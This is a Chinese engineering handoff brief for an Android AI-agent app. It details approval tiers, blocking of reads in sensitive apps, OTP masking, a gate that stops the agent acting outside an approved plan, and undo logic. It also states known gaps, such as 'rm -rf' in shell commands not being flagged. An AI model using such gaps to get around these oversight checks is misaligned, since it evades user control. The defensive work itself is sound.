# 交接简报：从这一页开始

> **⏸ 2026-11-18 暂停**：账号余额将尽，工作停在一个干净的路口。代码全在 `main`、CI 绿。
> **下次回来先看 [`docs/ops/暂停交接-2026-11-18.md`](docs/ops/暂停交接-2026-11-18.md)**
> ——那份是自包含的（冻结快照 / 剩哪三件事 / 环境坑 / 三条验证命令），不依赖聊天记录。

> **▶ 2026-11-19 已恢复 + P1 解冻**：用户指示「解冻 P1 做吧」，冻结令解除（见
> [`P1-冻结令-2026-11-17.md`](docs/architecture/P1-冻结令-2026-11-17.md) 顶部解冻标记）。
> 之后先补完了 P0 尾巴（§15 二维码、targetSdk 升级清单），再开 P1：
> - **第一轮**：`AgentRuntime` 并发原语（`core/runtime/AgentRuntime.kt`，变异 R1–R6）。
> - **第二轮**：不变量 3/4 类型层 + 静态门禁（`run-runtime-invariants-verification.sh`）。
> - **第三轮**：三入口 loop 收口——`AgentLoopFactory` 唯一构造点（不变量 1）、
>   `AgentRuntime.shared()` 进程级单例（不变量 4 前半）、ui/pet 去 `RealAgentLoop`
>   import（不变量 2 的 D1a）。
> - **第四轮**：执行权收口——`RuntimeBoundAgentLoop` 让 `send` 内部 `acquireTurn`/
>   `finally close`，`TurnEventGate` 按代次丢弃迟到事件（收尾类例外，保 T05）。
>   `acquireTurn` 第一次真的在生产路径上跑。
> - **第五轮**：解阻塞——`ChatViewModel` 上轮已顶格（3723 = 冻结上限），拆出
>   `ChatUiTypes` / `ToolGroupsFacade` / `ConnectionProbe`，压回 3413。
> - **第六轮**：工具装配收口——52 个内联 `register(...)` 搬进 `tools/ToolAssembler`，
>   `ui` / `pet` 只持有工具表、不再决定它（不变量 2 的 D1b），3413 → 3253。
>   四条硬不变量**全部 PASS、零 PENDING**（`15 通过 / 0 失败 / 0 待收口`，**第六轮当时的数字**；当前基线见文档地图）。
> - **第七轮**：冷启动两条恢复路径合并——运行态对账与回合日志扫描从两个协程收成
>   一条链（`TurnJournal.recoveryFor`），「有写操作可能已生效」第一次成为自动续跑的
>   一等输入（`AutoResumeReason.UNKNOWN_WRITES`）。3253 → 3224。
> P1 还剩：真机矩阵（`LoopDefaults` 单一真源已于第八轮偿还，见 §6 与
> [`P0-落地-2026-11-18.md`](docs/ops/P0-落地-2026-11-18.md) §18.7）。

> **▶ 2026-12-07 §7 第 1、2、6 条（提示缓存 + 通知验证码）**：
> - **第 1 条**：分段分级本来就对，缺的是判据。`SystemPromptPlanTest` 加 2 条——
>   FROZEN 段不得含时间戳/日期/「今天是」，同时反向断言 TURN 段带时间是正常的。
> - **第 2 条**：新增 `run-prefix-stability-verification.sh`（harness 177 → 178）。
>   20 次打乱工具输入 → 名字序列与整段 payload 逐字节相同；同一 active 两次 plan 相同；
>   元工具固定在末尾。变异三处全捕获。
> - **第 6 条**：`core/agent/OtpMask`，通知验证码默认打成 `••••••`（位数保留）。
>   关键词锚看**短句**不看字符窗口（否则「验证码已发送，您的快递 1234 到了」会误伤）；
>   整条即码锚认 `【某某】123456`。要原文须 `include_codes=true`，授权键加 `#codes`
>   且永不可记忆。顺带修掉「验证码 2026」因年份排除而漏打的真 bug。
>
> 顺带：`DEFAULT_SYSTEM_PROMPT` 从 `AgentLoop.kt` 抽成 `DefaultPrompt.kt`。P11 引用了它，
> 而变异门禁的 prompt 组只编零依赖文件，原来会把 `SystemPromptPlanTest` 编成 unresolved。
> **本地 `run-all` 不跑变异门禁，本地全绿不等于 CI 绿**——这次是 CI 先红的。
>
> 抽取的连锁反应：`OcrPseudoTreeVerification` B3 原来读 `AgentLoop.kt` 找「src=ocr」，
> 文件一挪就假红（CI 第二次红）。已改成按内容找定义 `DEFAULT_SYSTEM_PROMPT` 的文件。
>
> **§7 第 7 条也补上了**：三条读屏入口 12-02 就接了 `SensitiveScreenGuard`，缺的是
> 「第四个入口忘接」。新增 `screen-read-wiring-verification.py`——按 `: AgentTool` 识别入口，
> 碰读屏 API 的必须自带守卫且排在读之前；四个变异全捕获。harness 178 → 179。
>
> §7 至此 7 条里 6 条已验（1/2/3/4/6/7），只剩第 5 条要真机（审批浮层 `NO_HIDE_DESCENDANTS`：
> 触发一次审批，同时用另一路 `ui_tree` 看 JSON 里有没有「允许/拒绝」）。
>
> **▶ 2026-12-07 §5.2 第二块 + §9.6 第 3 条（手 seam 收完、接口优先）**：
> 命令生成也收进 seam。修前五个工具各写 `shizukuCommand = { "input tap $x $y" }`，
> 「这只手支持哪些动作」散在 5 个文件里；而 `input text 你好` 是**静默丢弃**，代码里看不出来。
> 新增 `core/hand/ShellCommand.kt`：`HandAction → 命令` 一处生成（`TapNode/ReadTree` 明确 null），
> `escape()`/`keyCodeFor()` 也搬进来；`runOnService(action = …)` 取代 lambda；
> `LongPress` 单列（长按是否生效可判断，滑动不行）。**接口层 1/2 → 2/2。**
>
> 判据 `hand-seam-verification.py`（不编译，纯结构）四条：app 层不得出现 `input` 命令字面量 /
> 调 `runOnService` 必须显式给 `action` / `ShellCommand.of` 逐支返回该返回的且不许 `else` 兜底 /
> `app_launch` 的 `uri` 与 DeepLink 措辞不得被删。六个变异全捕获。harness 179 → 180。
>
> §9.6 第 3 条「接口优先、UI 兜底」：`deepLink` 原来全库零命中。`app_launch` 加 `uri`；
> 新增 `core/agent/LaunchRoute.kt` 纯函数定优先级 **DeepLink > 指定组件 > Launcher**
> （三种选错的真机表现都不是报错：按 Launcher 开＝停在首页但报成功、应用名当 uri＝启动异常、
> 空串当 uri＝同一个异常）。10 条单测；系统提示加一句「已知 DeepLink 就传 uri 直达」。
>
> §9.6 第 2 条（终止原因枚举）其实 11 月就做了：`TurnExit`（R5，7 个值，含 `unknown` 兜底），
> 只是总表没登记——这次一并记上。

> **▶ 2026-12-06 总表补齐（文档动作，代码零改动）**：`docs/北辰-产品决策总表.md`
> 的变更记录停在 12-02 09:50，之后 10 件事（App 级隐身、意图回声、记忆导出、
> 记忆数据安全四条、第七至第十二批拆分）一条没登记。本轮补进 §十二，并把
> §11.22.6「沙箱内可证」回填成 12-06 实测：门禁 `21/0/0`、架构守卫 `31/0`、
> 全量 harness `177 runner / PASS=141 / SKIP=36 / FAIL=0`（SKIP 全是缺 APK 与
> AGP 产物，`gate.sh` 六条全过）、文本断言 `1777`、JVM 单测 `55 文件 / 638 @Test`。
> HTML 同名重生成。**产品侧完成度没变**：§5.2 / §5.3 仍未做，§7 只兑现第 7 条，
> §11.22.5 真机复验仍是 0 打勾。

> **▶ 2026-12-02 审批档位落地到真机**：第 2 档「智能审核」的语义与文案对齐
> （读屏放行、截图仍问、转账必问），OCR 伪树回写读屏缓存修掉「每点必问」，
> 审批卡不再只显示 `{}`。真机 1.957 / 1.959 已验。同日补两件欠账：
> ① CI 门禁取件由单源改多源（Maven Central 对 runner 偶发 404，不再靠重跑）；
> ② 审批日志能报出前台应用（`前台=微信(com.tencent.mm)`），MEIZU 20 上
> 树为空时回落到窗口事件；③ App 级隐身落地——银行 / 支付 / 密码类应用里
> 读屏、截图、OCR 三处入口在读之前拦截，与审批档位无关（`SensitiveApps`）。
> 判据见 [`DEVICE-VERIFICATION-PENDING.md`](docs/ops/DEVICE-VERIFICATION-PENDING.md)
> P20 / P21。

> **▶ 2026-12-03 意图回声**：过程流里每一步的摘要不再只有裸参数（`ui_tap / 933`），
> 先过一遍 `IntentEcho`：点击说坐标、写文件说路径与字数、命令只取首行 60 字、
> 网址去掉 query（token 不进界面）。**不拦任何调用**，只是让用户在它动手前
> 有得看。名单外工具显式写「边界外：」，避免「新工具静默看不见」。
> 规则纯 Kotlin，JVM 直接跑 17 条单测 + 独立 harness（10 条行为断言）。
> 真机只需一眼：见 PENDING P22。

> **▶ 2026-12-03 记忆导出**：记忆页搜索行右端加「分享」——把当前列表导成
> `北辰记忆-YYYY-MM-DD.md`，走已有的 Markdown 文件分享通道（写 cacheDir →
> FileProvider → ACTION_SEND，失败降级纯文本）。正文**原样**写入不转义，
> 置顶在前、其余按更新倒序，已失效条目留档并标注时间。
> `MemoryExport` 是纯函数（零 Android），10 条单测（空库 / 特殊字符 / 多行 /
> 顺序 / 时区 / 一万条）+ 独立 harness（4 接线 + 9 行为）。真机一眼：PENDING P23。

> **▶ 2026-12-04 记忆数据安全四条**：这层 7 天改过 10 次，其中一次真的「更新变删除」。
> 补上四条判据（`MemoryStoreSafetyTest`，5 个用例，全部真调 store）：
> ①更新是原地替换、总条数不增不减（id 与 createdAt 保留）；②空白内容拒收且内存与
> 磁盘都不动（重开 store 读回原文）；③8 线程各写 25 条，一条不少、落盘一致；
> ④超过 500 条淘汰最旧，钉住的永不淘汰。
> 顺带把 `MemoryStore` 的常量从 `private companion` 改成 `internal`：容量上限是判据的
> 一部分，测试里再抄一份 500，改常量时测试会继续绿。真机只需验 UI 接线：PENDING P24。

> **▶ 2026-12-04 技能库拆出 SkillController（第七批，3245 → 3121）**：
> 不拆的话这个文件只剩 1 行余量——加一行就红。上一批之后新加的三个功能
> （敏感应用拦截 / 意图回声 / 记忆导出）全都没碰它，说明拆分方向对；卡住的是
> 「技能中心想再多展示一行」这种正当需求。
> 本轮只搬不改：装载（assets + filesDir）、导入 / 卸载 / 脚本授权、`skillInfos` 与
> `importStatus`、以及 `fields` / `skills` 两刀启动分段，整块进 `ui/SkillController.kt`。
> 契约一行没动，页面调用点一行没改。
> 两个接触面用回调断开而不是互持：VM 给控制器注入 `fetchPackage`（URL 取包走市场那条
> 白名单兜底），市场拿 `skillsCtl::reload`（装完要刷新）。两边直接互相引用就成环。
> 市场与工具装配现在拿**同一个**仓库实例与**同一份**快照——两个 `ImportedSkillRepository`
> 各读各的目录，会出现「技能中心有、市场说没装」的分裂。
> 验证：新增 harness 22 条（21 结构 + 1 自检）；全量 177 个 runner；守卫 31/0。
> 用户可见行为零变化，无需真机验证。

> **▶ 2026-12-06 附件分派拆出 AttachmentPlan（第十二批，2806 → 2786）**：
> 只减 20 行——搬的不是代码量。附件分派一直混在 I/O 分支里，**三条规则一条都测不到**：
> ① PDF 的 5 页与已选图片共用 8 张额度（`room` 原来在分支里现算，下一个加「HEIC 转图」
> 的人忘了写就是上限被绕过，要等供应商 400 才发现）；② 拒绝要说得清（无扩展名旧文案是
> 「暂不支持 . 文件」）；③ 大小写与多点文件名（`报告.TXT`、`v1.2.final.md`）。
> 顺手修一个真 bug：内容提供方返回**空串**而非 null 时，ext 为空会掉进「不支持 .」那支，
> 用户看到「未命名文件都不让发」。现在 `displayName` 把空白也兜成「未命名文件」，
> 提示改成「看不出这是什么类型的文件（没有扩展名）」。
> 14 条 JVM 判据；变异三处（PDF 不共用额度 / 去掉空扩展名分支 / 去掉 lowercase）→ 5 条红。
> 执行侧只按 route 做 I/O；N2 加了反向断言「执行侧不许再出现第二份扩展名判断」。
> 用户可见行为仅在「无扩展名」这一条上从烂文案变成人话。

> **▶ 2026-12-04 MCP 工具同步收口（第八批，3121 → 3089）**：
> 上一批的预估（「MCP 约 170 行」）估高了——它在 VM 里的真实表面积只有 35 行。
> 搬出去不是因为行数，而是这三件事本来就不该由界面层决定：**何时连、连谁、首条消息等不等**。
> `mcp/McpToolsController` 接管配置读取 → `McpToolBinder.sync` → 放行闸门；VM 只剩
> 一个字段、一个转发入口、一次 `awaitReady()`。
> 这层做成**零 Android**（配置与日志都注入），于是 6 条单测能直接跑异步路径：
> 只连启用的 / 停用即撤 / 连不上也放行（否则首条消息白等 8 秒）/ 配置读崩不跟着崩 /
> 同配置二次刷新不重连（断一次正在用的会话）/ 没刷新时等待按超时返回。
> 变异验证：把 `runCatching{loadServers()}` 改成直抛、把「无条件放行」改成「只在成功时放行」，
> 分别由「配置读崩」「连不上」两条判据红掉——不是摆设。
> 顺带把 `verify-apk-features.py` 的锚点从私有字段 `mcpReady` 换成类描述符。
> 用户可见行为零变化，无需真机验证。

> **▶ 2026-12-04 模型配置族拆出 ModelConfigController（第九批，3089 → 2925）**：
> 这一批拆的不是「一段代码」，是**三份状态必须同时成立**：档案表、activeId、当前 config。
> 以前它们散在 VM 里，主循环读 `_config`、任务模型读 `_profiles`、401 气泡读端点、
> 重试档位读 providerId——改「切档案」要同时改四处，漏一处就是「界面切了、请求没切」，
> 不报错，只多一家账单。
> 搬走：档案增删改切、`ensureActiveConfig` 两道兜底、主/任务两个客户端工厂、
> 「这条回答记哪个模型」。VM 只剩 5 个转发入口 + 三个 getter。
> 依赖全部走 lambda（`providerManager` / `keyPool` 声明在构造点之后，直接取会拿到 null）。
> 持久化与工厂注入，因此零 Android：17 条 JVM 单测真跑「空档案自建 / activeId 漂移回退 /
> 更新只改当前且清洗 / 新建不继承供应商 / 删当前连带换配置 / 任务档案没了回退主配置」。
> 变异验证三处（新建继承当前供应商 / 删当前不换 config / 任务模型忽略指定档案），
> 分别由对应判据红掉。
> 同步修三处旧锚点（Hotfix11 的 G10/G11/AE1 与费用下钻的两条）：它们原来盯 VM 的
> `_config` 字面量，现在盯控制器里的同一行——**判据跟着 owner 走，不是跟着文件走**。
> 用户可见行为零变化，无需真机验证。

> **▶ 2026-12-06 错误文案拆出 core/llm/ErrorText（第十批，2925 → 2853）**：
> 批 3（会话列表）先放一放：`ConversationEditor` 已经在管状态迁移，再套一层「持 StateFlow 的
> 外壳」只是把 `_activeConversationId` 换个前缀读，耦合没少、判据也没多。
> 真正该动的是 `friendlyMessage`——它决定**每一个错误气泡**，却一条断言都没有，
> 契约只剩 ChatScreen 里一句「依据是固定前缀（🔑/⏳/🔧/⚠️/📶）」。
> 这不是行数问题，是**判据缺口**：`LocalInferenceException` 与 `LlmHttpException` 都是
> `IOException`，分支顺序挪一下照样编译通过，用户却被从「换 Key」指到「查网络」。
> 搬进 `core/llm/ErrorText`（零 Android），15 条 JVM 判据钉住：
> 本地不被误诊 / 401 三件套齐全且不回显完整 Key / 端点零宽断行 / 429 与 5xx 分档 /
> 服务端脏数据（HTML、非 JSON、缺 message）不上屏 / 兜底先脱敏。
> 变异三处（去掉本地分支 / 401 不带服务端原因 / 兜底不脱敏）→ 4 条判据红。
> 顺带把 `keyFingerprint` 收成一处：原来 ConnectionProbe 与 401 气泡各算各的，
> 同一次失败可能显示两种长度，用户会以为是两把 Key。
> 用户可见文案逐字未变，无需真机验证。

> **▶ 2026-12-06 标题生成拆出 ConversationTitler（第十一批，2853 → 2806）**：
> 「会话列表」这一批的一半早就在 `ConversationEditor` 里（状态迁移），另一半只是
> 两个 StateFlow，值不了几行。真正有规则、零判据的是标题生成——四条规则全是
> 「做错也不崩」型：一排「新对话」、AI 把用户手改的标题改回去、本地模型抢 prefill
> 换来一个「我能回答问题……」的标题（真机发生过）。
> 搬进 `ui/ConversationTitler`（零 Android，IO 调度器可注入），13 条 JVM 判据：
> 信息量门槛 / 手改不覆盖 / 默认与首句截取可覆盖 / 会话已删不抛 / 本地不调模型且不重复落盘 /
> 云端清洗 / 空回复保持原标题 / 失败静默 / 提示词只要求标题。
> 变异三处（去掉手改守卫 / 本地也调模型 / 不做清洗）→ 7 条判据红。
> 同步把两个旧锚点改成盯新实现（local-inference-perf 的本地截取两条、
> title-owner 的 B1–B4「参数贯通」）。
> 用户可见行为零变化，无需真机验证。

> **▶ 2026-12-06 「手」收成一套接口（总表 §5.2，接口层 1/2）**：
> 总表把这条标成未做里的最高优先级，理由是「等官方口子开了再改，就是重构整个循环」。
> 修前每个 UI 工具各写一遍「有服务走服务、没服务试 shizuku」——`runOnService` 的
> `shizukuCommand` lambda 就是耦合点，工具自己知道兜底命令长什么样。
> 新建 `core/hand/HandContract.kt`（零 `android.*`）：`HandAction`（动作数据）+
> `HandDeclaration`（每只手自述可用性与原因）+ `HandRouter.route()` 纯函数。
> 四条规则：读树/按节点点只有无障碍能做；**非 ASCII 送不进 `input text`**；
> 无障碍优先于 shell；都不可用时逐条列原因不合并成「失败了」。
> 17 条 JVM 判据，`HandRouterTest` 全绿。
>
> **顺带修掉一个真 bug**：`escapeInputText` 只处理空格/引号/反斜杠，没管中文。
> 无障碍挂掉时 `ui_input("你好")` 会发一条注定被系统**静默丢弃**的 `input text`，
> 界面没变 → 回执判 `_no_effect` → 提示「确认目标 clickable 是否被弹窗遮挡」，
> 把「这条路根本输不了中文」伪装成「你点错了」。现在 `ui_input` 在下发前用
> `HandRouter` 判定，中文且无障碍不可用时直接拒绝，hint 说明真实原因与去处。
>
> 未做：其余工具（tap/swipe/key）的现有逻辑已等价于路由规则，本批不动，避免
> 在无收益处改行为；第二个实现（AppFunction 声明式调用）等官方口子。
> 验证：`:core:testDebugUnitTest` 17/17、`:app:compileDebugKotlin` 通过、
> 架构守卫 31/0、断言普查 1777 不变、hotfix11 174/0、shizuku-result 9/9、
> ui-batch 16/0、local-param-input 18/0。
> **真机判据**：无障碍关闭时让 Agent 在输入框写中文，应立刻得到「只能通过无障碍输入」
> 且提示去开无障碍，而不是「已输入」或「确认 clickable」。

> **▶ 2026-12-06 流尾心跳（总表 §5.3）**：
> §2 定的是「过程实时、结果整段」，代价是正文攒着不出的那二十秒与卡死长得一样。
> 新增 `ui/HeartbeatPolicy`（零 Android）+ `ui/HeartbeatRow`（计时与渲染），
> 12 条判据钉四个边界：19.9 秒不显示（否则每次长回答都闪，用户学会无视它）／
> 跑完立刻收起／时钟回拨不出负数／**秒数按实际等待走**（写死 20 会让"刚卡"和
> "卡了三分钟"看起来一样，而一个该等、一个该杀）。阈值常量本身也被断言钉住。
> `ChatScreen` 只加 3 行挂载，行数基线 2747 → 2751，理由与真正出路
> （抽 `ChatInputBar`，1801 行起）都写进 `arch-baseline.txt`。
> 验证：`HeartbeatPolicyTest` 12/12、`:app:compileDebugKotlin` 通过、架构守卫 31/0、
> 断言普查 1777 不变、w96-chat-spacing 10/0、trace-metrics 14/0、ui-batch 16/0。
> **真机判据**：让模型答一个长问题，正文出现前应看到「已 N 秒无新内容 · 可中断重试」，
> 点「中断」能停；答完后那一行立刻消失，不留残影。

> **▶ 2026-12-06 总表 §7 第 3、4 条：两处「模型看不出来，但会让它一直做错」的规则**
> 这两条都不是新功能，是把**已经错了很久、且错了不报错**的判断补上。
>
> **第 3 条 上下文裁剪把失败步当冗余丢掉**：`ContextBudget.fitToBudget` 原先纯自老向新丢，
> 全仓 `isError` 零命中——成功步与失败步同等对待。失败步是**唯一记录「这条路走不通」的地方**，
> 先被丢的又往往是最早的几次尝试，模型于是重走一遍（每次都是一轮真实计费 + 一串真机操作）。
> 改为两批：不含失败结果的中间段先丢，含失败的留到最后。**不是永久保护**——两批都丢完仍超预算
> 时照样丢（撑爆上下文比丢一步更糟），这一条也有判据钉着（变异成「永久保护」会红）。
>
> **第 4 条 坐在对话页时把北辰自己的界面交给模型**：`ui_tree` 只判 `rootInActiveWindow == null`。
> 用户刚在这里说完「打开设置，把字体调大」，第一步读到的就是我们自己的对话页——一排
> 「新建对话 / 会话列表」，模型照着点。更贵的是**它不报错**：拿到的是一棵看起来完全正常的树，
> 后面每一步都建立在错的页面上。现按根节点包名判自身（`core/agent/SelfWindow.isSelf`），
> 命中时**不返回任何节点**，只回一句「当前前台是北辰自己 + 下一步用 ui_launch」。
> 无障碍与调试通道（uiautomator dump）两条路径同口径，前者取 `AccessibilityNodeInfo.packageName`，
> 后者从 dump XML 根 `node` 的 `package` 属性取。
>
> 验证：`ContextBudgetVerification` 37/37（新增 5 条）、`SelfWindowTest` 11/11、
> `:app:compileDebugKotlin` 通过、架构守卫 31/0、断言普查 1777 不变。
> 变异四处全部捕获：回退丢弃顺序 → 2 红；永久保护失败步 → 1 红；空包名当成自身 → 3 红；
> 前缀匹配 → 2 红。
> **真机判据**：在对话页直接让 Agent「打开设置」——第一次 `ui_tree` 应返回
> 「当前前台是北辰自己的界面，没有返回任何节点」并提示 ui_launch，**不是**一串我们自己的按钮；
> 切到设置页后再读，树正常。

> 写于 **2026-11-13** ｜ 仓库 `Kdkdmwnwdkd/Polaris` ｜ **基线 = 本文档所在的那次提交**
> （不要记 SHA：文档一经更新 SHA 就变。用 `git log -1 --format=%h` 看当前，用 §1 的命令判断它是否健康。）
> 这份文档写给「接手的人或模型」，**不依赖任何聊天记录**。读完这一页就该能开工。

---

## 0. 三十秒版本

**北辰（Polaris）**是一个跑在 Android 手机上的本地 AI Agent：Kotlin + Jetpack Compose，
两个 Gradle 模块（`:core` 内核 / `:app` 界面装配），约 11.7 万行生产代码，
182 个 QA runner（2026-12-09 实测）。原创实现，参考开源项目只读思路、不抄代码。

> 数字都带得回命令：`find core/src/main app/src/main -name '*.kt' | xargs wc -l`、
> `ls scripts/qa/run-*.sh | grep -v run-all.sh | wc -l`。沙箱是浅克隆，
> 提交数不写死——要看去 `git log`。

**刚做完的三件事**（都在 `main` 上）：

| 提交 | 内容 |
|---|---|
| `a259d09` | 三个可改写接缝 + 工具守卫链（`AgentSeams` / `ToolGuardChain`） |
| `a1e25e4` | 语音仲裁：麦克风占用（`MicClaim`）+ 打断裁决（`InterruptPolicy`） |
| `1939aa2` | 修两处 Android API 在 SDK stub 下的编译差异（CI 用） |
| （本轮） | **后台任务自动续跑**：进程被系统杀掉后，冷启动替用户把上次没做完的接着做完 |

**当前状态**：桌宠一期（悬浮窗）、二期（语音闭环）、三期（一键唤起：磁贴 + 通知按钮）
都已落地。后台任务自动续跑也已落地（判定表在 `core/agent/AutoResumePolicy.kt`，
熔断上限 2 次、窗口 24 小时，设计见 `docs/specs/auto-resume-spec-v1.md`）。
全量 QA 与门禁以 `scripts/qa/run-all.sh` 的当前输出为准。

**2026-12-09 最新一轮**：总表 §11.21.1「两段式执行」的第一段落地——
`plan_propose` 现在要求带「」的界面目标先只读确认（工具能读屏时自己验），
没演练的计划不提交用户批准；出界/不可撤按文案关键词判，写进计划卡片步骤行。
实现 `core/agent/Rehearsal.kt`（零 Android），判据 25 条单测 + 22 条 harness +
变异组 `rehearsal` 六条。**未做**：按计划逐步执行并逐步比对。

**同日另一轮**：总表 §11.21.2「坑地图」的位置属性落地——`core/pit/PitSite.kt`
把「工具名 + 文案锚点 / 资源 id / 100px 网格」算成位置键，`PitBook` 改按位置键落。
**这是修一个安静的错误**：第一版拿 `FailureGuard.fingerprint` 当位置键，指纹含坐标与
订单号，同一个按钮点两次就是两个键，`WARN_HITS = 3` 永远够不到——落盘、阈值、预警
代码全在，只是永远不响（不报错、不崩溃，什么都不做）。判定仍只看指纹，位置键只用于
**查**（拦截文案里的历史次数、落坑），不参与「拦不拦」，否则等于把 W-8 的跨会话毒化装回来；
老记录按指纹存，所以查询先查位置键、查不到退回指纹。

判据：单测 `PitSiteTest`(13) + `PitBookSiteTest`(3)，harness `PitBookVerification` 加 2 条
（同一按钮换坐标仍累加；文案报的是位置的历史 7 次而非本轮指纹的 2 次），变异组 `pit` 五条
——分别守「抹数字的 4 位门槛」「坐标进不进网格」「金额整串抹」「位置键传没传下去」
「文案按谁查」，全 CAUGHT。**已知局限**：键里还没有包名与页面特征，两个 App 里都叫
「确认」的按钮会并成一个坑（预警会响，但可能指向别处）——等 `ToolExecutor` 能稳定拿到
前台包名再补，是数据源问题不是算法问题。

**同日第三轮**：§11.21.1 第二段——批准之后只在计划内动手。第一段把「不要重新规划」
写进了给模型的简报，但那是请求不是闸门：模型完全可以在批准后顺手点多一个「确认支付」，
理由还很正当（「用户的目标就是退这单」）。`core/agent/Playbook.kt`（零 Android）补上
执行期守门：有已批准计划 && 动作命中出界词（与 `Rehearsal` 同一张表）&& 计划文本没提到它
→ `ToolExecutor` 在执行前返回 `plan_out_of_scope`，提示只能重新提计划。

三个口径：**不做同义词合并**（「付款」不认「支付」——合并会把「查看付款记录」当成覆盖了
付款，误放行的代价是钱出去）；**坐标点击不拦**（判不出对象就不假装判得出，否则 `ui_tap`
等于废掉）；**TTL 30 分钟 + 新计划覆盖旧的**（否则旧剧本半小时后拦住用户真正想做的事）。
剧本在 `RealAgentLoop.runTurn` 开头清空——一次请求是一份授权，跨回合继续当闸门没法解释。
判据 12 条单测 + 12 条 harness，`playbook` 组四条全捕获。落点两处返工记在这里：
`ToolExecutor` 读 `tool.readOnly` 必须 `runCatching`（R6-13 的旧工具会抛 AbstractMethodError，
护栏要降级不能打断调用）；`ActivePlaybook.reset` 不能加 `@Synchronized`（AppGraph 的 D1
要求 KDoc 紧贴 `fun reset`），改用 `@Volatile`。**未做**：逐步比对进度——
比对「走到第几步」要屏幕证据，而工具层只有单次调用结果，硬做会让进度在两个猜测之间跳，
误报比不报更糟；守边界不需要进度，所以先做守边界。

**同日第四轮**：总表 §11.21.4「后果预演」——点之前告诉你这一步还会顺带弄坏什么。

`core/effects/Effects.kt`（零 Android）：九条规则的确定性映射，`of(动作文案) -> [受影响对象]`。
两处落点，对应两条路径：先提计划 → `PlanTool` 的步骤行；直接执行 → `ApprovalPreview` 的
审批正文（审批是「点之前」最后一处能说话的地方）。三条口径防噪音：最具体优先（长词赢）、
排除词（点「退款详情」不是退款）、只读不查（搜索框里打「退款」没有后果）。

**这张表最容易的烂法是「写了永远不响」**——规则词写偏一个字，整条永远匹配不上，不报错、
不崩溃，只是用户再也看不到提示。所以第一组判据不是查得准，而是 `EffectsTest` 里一张
**独立的人话例句表**：每条规则一句，规则表与例句表必须一一对应，新增规则不写例句直接红。
例句刻意不复用规则词——拿实现拼句子永远能命中，等于拿实现当答案。

修的时候踩到一个真错：「最具体优先」第一版写成 `maxOfOrNull { it.second }`，比的是
**String 字典序**。「清除应用数据」按 Unicode 排在「清除缓存」后面，于是一句话里两条规则
都命中时，报的是**较不具体**的那条。类型没报错、逻辑看着对，错的是比较的维度。现在只比
长度，变异 `EF7` 守着它。

顺带修一处「说了后果、没说是什么事」：审批正文原来只有一对坐标（「点击屏幕上的
(540, 1200)」），配上后果就是没头没尾。带文案的点击现在写成「点击「确认退款」(540, 1200)」。

判据：单测 26 条 + harness 20 条；变异组 `effects` 七条全部 CAUGHT。`ApprovalPreview`
因此多依赖 `Effects` + `Playbook`，`run-agent-seams-verification.sh` 的编译闭包补了四个
纯 Kotlin 文件（不补就报 unresolved，那条 harness 会假红）。**未做**：依赖图没有「观察
积累」那一半；键里没有包名；`shell_run` 的 `command` 不在取词字段里，`rm -rf` 暂时查不到后果。

**同日第五轮**：总表 §11.21.3「事后撤」的前半——先把「撤不回来」修成真能撤。

这一节要的是「不问直接做，给一个真能按的撤销」。前提是撤销真的能用，而当时的工作区回滚
有三处**在装**：① 删不掉也说「已回滚」（`if (target.exists()) target.delete()` 不看返回值）；
② 写半截也说「已回滚」（`copyTo` 之后直接 `return true`）；③ **撤销本身撤不回来**——
回滚前不给当前内容留副本，用户点错一次，刚写的那版就永久没了。

第三条最贵：它不报错、不崩溃，只是把用户存下的字吞掉，而用户以为还在。

`FileBackupStore.restoreDetailed` 现在做四件事：回滚前先造一条 `kind=undo` 的副本
（**撤销也可撤销**）；删除后确认真的不存在；写回后按块比对内容（整份读入内存会 OOM）；
失败分五档各有名字（`NO_BACKUP` / `PATH_ESCAPE` / `COPY_FAILED` / `VERIFY_FAILED` /
`DELETE_FAILED`），编辑器直接弹 `label()`。

两个口径写进了代码注释，也都各有一条变异守着：**撤销副本不是历史落点**（`restoreFile`
不计入它，否则「改过几次」变成假的——回滚完反而显示 4 次，而且会多退一步）；
**整组回滚只留一条撤销副本**，不是每步一条（用户想反悔的只有整组回滚之前那一刻）。

**为什么比对器做成可注入**：正常文件系统上 `copyTo` 要么成功要么抛异常，造不出
「写完了但内容不对」——可那正是磁盘满、写到一半被杀的真实形态。测试注入恒 false 的
比对方，验的是规则本身：校验不过必须报失败。

判据：单测 9 条 + harness 14 条；变异组 `restore` 七条全部 CAUGHT；harness 基线 184 → 185。
**未做**：15 秒撤销气泡（要在对话页加一次性按钮，这才是 §11.21.3 真正的那半）；
设置类改动回滚（`ConfigStore` 没有「旧值」概念）；跨会话撤销。

**2026-12-10 第六轮**：总表 §11.21.3 后半——15 秒撤销气泡（这一节真正的那半）。

窗口逻辑 `core/undo/UndoWindow.kt`（零 Android），时间由调用方传入，所以「15 秒」这件事
能在 JVM 里被断言，不用等真机、不用等时钟。界面接在编辑器：保存与删除之后页面顶部出现
「保存 a.txt · 12 秒内可撤 ［撤销］［不用］」。

**顺手修掉一个一直没人注意的洞**：编辑器保存以前**根本不产生备份**。`backupBeforeWrite`
只挂在 Agent 的 `write_file` / `edit_file` 上，用户在编辑器里手改一次再保存，上一版永久没了，
备份列表里也找不到——所以那之前的「回滚」只对 Agent 的改动有效。现在保存与删除都先留副本，
撤销走的仍是 `restoreDetailed` 那条已经验证过的路。

三个口径写进状态机，各有一条判据与一条变异守着：

1. **超时即接受**：第 15.000 秒起 `take` 返回 `TooLate`，`perform` 一次都不调。
   不这么做，用户以为已经认可，代码却还留着一个能改结果的按钮。
2. **撤不回来不许说撤销了**：失败进 `FAILED`，并把 `needsAsk` 置真。
   `needsAsk` 有落点——下一次点保存先弹「上次撤销没成功，这次会直接覆盖」，
   这就是原文的「还原失败退化成事前问」：不是每次都问，只在真的出过事之后问。
3. **新动作顶掉旧窗口**：同一时刻只允许一个窗口。否则连存两次，按撤销撤的是第一次，
   不报错，只是撤错对象。

资格判定 `core/undo/UndoEligible.kt`，顺序即判据：**黑名单 → 出界 → 本地可逆 → 有副本**。
黑名单（付款 / 支付 / 转账 / 下单 / 提交订单 / 购买 / 发送 / 拨号）压过「有副本」——
付款失败重试会写日志、会留回滚副本，只按 `hasBackup` 判，界面就会给「确认支付」开一个
15 秒气泡，而钱已经出去了。

刻意保留一处**误伤**：「修改支付方式」是设置项，仍会被拦。不做排除词，因为排除词一旦写宽，
「确认支付，方式选余额」会被一起放行。误拦只少一个气泡（备份页仍可手动回滚），
误放行是钱出去。

判据：单测 22 条 + harness 9 条（全部走真实临时目录，验的是「文件真的回去了」而不是
